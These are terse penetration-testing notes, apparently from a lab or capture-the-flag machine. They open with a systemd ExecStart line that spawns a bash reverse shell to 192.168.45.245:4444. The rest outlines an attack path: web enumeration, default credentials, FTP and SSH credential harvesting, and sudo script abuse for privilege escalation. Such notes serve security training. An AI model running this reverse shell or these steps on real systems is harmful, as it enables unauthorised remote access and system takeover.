ExecStart=/bin/bash -c "bash -i >& /dev/tcp/192.168.45.245/4444 0>&1"

22,80,2121(ftp)

enum 80 govuster ,find login page, default creds, get creds for ftp, 
be careful with enum in ftp ,dont miss ls -la, get ssh creds
# priv esc
sudo -l script abuse
